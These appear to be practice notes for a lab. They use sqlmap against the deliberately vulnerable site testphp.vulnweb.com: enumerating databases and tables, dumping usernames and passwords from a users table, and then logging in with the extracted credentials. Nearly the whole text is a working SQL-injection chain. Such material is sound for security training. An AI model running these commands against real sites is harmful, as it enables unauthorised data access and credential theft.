sudo apt-get install sqlmap
sqlmap -h
sqlmap -u "http://testphp.vulnweb.com/artists.php?artist=1"
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --dbs
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acuart --tables
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acuart -T users --columns
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acuart -T users -C uname --dump
sqlmap -u http://testphp.vulnweb.com/listproducts.php?cat=1 -D acuart -T users -C pass --dump


## **Test Login with Extracted Credentials**

**Manual Step:**

- Navigate to: `http://testphp.vulnweb.com/`
- Username: `test`
- Password: `test`
- **Successful login confirmed**